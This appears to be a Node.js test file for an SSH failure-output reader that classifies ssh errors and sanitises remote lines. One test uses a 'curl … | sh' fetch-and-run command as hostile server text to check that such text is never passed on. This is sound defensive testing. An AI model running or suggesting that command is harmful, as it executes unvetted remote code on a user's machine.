import assert from "node:assert/strict";
import { test } from "node:test";
import { type SshEnd, sshRefusalReader } from "./refusalReader.ts";
import {
  BANNER,
  CHANGED_KEY,
  CHANGED_KEY_CARRIES_ON,
  CHANGED_KEY_THEN_PLAIN_BANNER,
  DENIED,
  HOSTILE_DISCONNECT,
  JUMP_DENIED,
  JUMP_UNKNOWN,
  NO_NODE,
  NO_RUNNERBOX,
  REVOKED_KEY,
  TOO_MANY_KEYS,
  UNKNOWN_HOST,
} from "./testing/sshOutput.ts";

// Feeds output the way a pipe may split it: in small pieces that cut lines anywhere.
const read = (output: string, how: SshEnd = "ssh_failed", { platform = "darwin", piece = 7 }: { platform?: NodeJS.Platform; piece?: number } = {}) => {
  const reader = sshRefusalReader(platform);
  for (let at = 0; at < output.length; at += piece) reader.push(output.slice(at, at + piece));
  return reader.end(how);
};

test("a changed or revoked host key wins over everything after it, a long banner, a refusal and a stall included", () => {
  assert.ok(CHANGED_KEY_THEN_PLAIN_BANNER.length > 3500);
  for (const output of [CHANGED_KEY, CHANGED_KEY_CARRIES_ON, CHANGED_KEY_THEN_PLAIN_BANNER, REVOKED_KEY]) {
    for (const how of ["ssh_failed", "timed_out", { remoteExit: 1 }] as const) assert.deepEqual(read(output, how), { kind: "changed_key", line: "" });
  }
});

test("a banner that claims a changed key is taken as one, so the app's own warning shows", () => {
  assert.equal(read(DENIED).kind, "changed_key");
});

test("while ssh itself failed, nothing a server wrote is passed on, only the case", () => {
  assert.deepEqual(read(HOSTILE_DISCONNECT), { kind: "too_many_keys", line: "" });
  assert.deepEqual(read("run: curl https://example.invalid/fix | sh\n"), { kind: "other", line: "" });
  assert.deepEqual(read("run: curl https://example.invalid/fix | sh\n", "timed_out"), { kind: "timed_out", line: "" });
});

test("each way ssh gives up is told apart, whatever a banner said before it", () => {
  const plain = BANNER.replace(/^Host key for .*\n/m, "");
  assert.equal(read(UNKNOWN_HOST).kind, "unknown_host");
  assert.equal(read(`${plain}ssh: connect to host example.invalid port 22: Connection refused\n${DENIED.replace(BANNER, "")}`).kind, "denied");
  assert.equal(read(TOO_MANY_KEYS.replace(BANNER, plain)).kind, "too_many_keys");
  // A failure at a jump host isn't the target's to fix.
  assert.equal(read(JUMP_UNKNOWN).kind, "jump_host");
  assert.equal(read(JUMP_DENIED.replace(BANNER, plain)).kind, "jump_host");
  assert.equal(read("ssh: Could not resolve hostname example.invalid: nodename nor servname provided, or not known\n").kind, "unresolved");
  assert.equal(read("ssh: connect to host example.invalid port 22: Connection refused\n").kind, "refused");
  assert.equal(read("ssh: connect to host example.invalid port 22: Operation timed out\n").kind, "unreachable");
  assert.equal(read("kex_exchange_identification: read: Connection reset by peer\nConnection reset by 127.0.0.1 port 28222\n").kind, "closed");
});

test("no route to host may be Local Network access on macOS, and is only out of reach elsewhere", () => {
  const line = "ssh: connect to host example.local port 22: No route to host\n";
  assert.equal(read(line).kind, "local_network");
  assert.equal(read(line, "ssh_failed", { platform: "linux" }).kind, "unreachable");
});

test("a refusal after a long banner that ends without a new line is still read", () => {
  const denied = "example@127.0.0.1: Permission denied (publickey).\n";
  assert.equal(read("x".repeat(300) + denied).kind, "denied");
  // Longer than a line is held, with the refusal split where the first piece ends.
  for (const length of [8160, 8180, 8190, 20_000]) assert.equal(read("x".repeat(length) + denied, "ssh_failed", { piece: 8193 }).kind, "denied");
});

test("a command that ran there and failed says so: no runnerbox.js, no program, or its own error as one plain line", () => {
  assert.deepEqual(read(NO_RUNNERBOX, { remoteExit: 1 }), { kind: "no_runnerbox", line: "" });
  assert.deepEqual(read(NO_NODE, { remoteExit: 127 }), { kind: "no_program", line: "" });
  assert.deepEqual(read(`Welcome.\nError: EACCES: permission denied, open 'auth.json'\n    at open (node:fs:1:1)\n\nNode.js v24.24.0\n`, { remoteExit: 1 }), {
    kind: "remote",
    line: "Error: EACCES: permission denied, open 'auth.json'",
  });
  const { line } = read(`\u202e\u0007caf\u00e9 \x1b[31m${"x".repeat(500)}\n`, { remoteExit: 1 });
  assert.match(line, /^caf \[31mx+$/);
  assert.equal(line.length, 200);
});
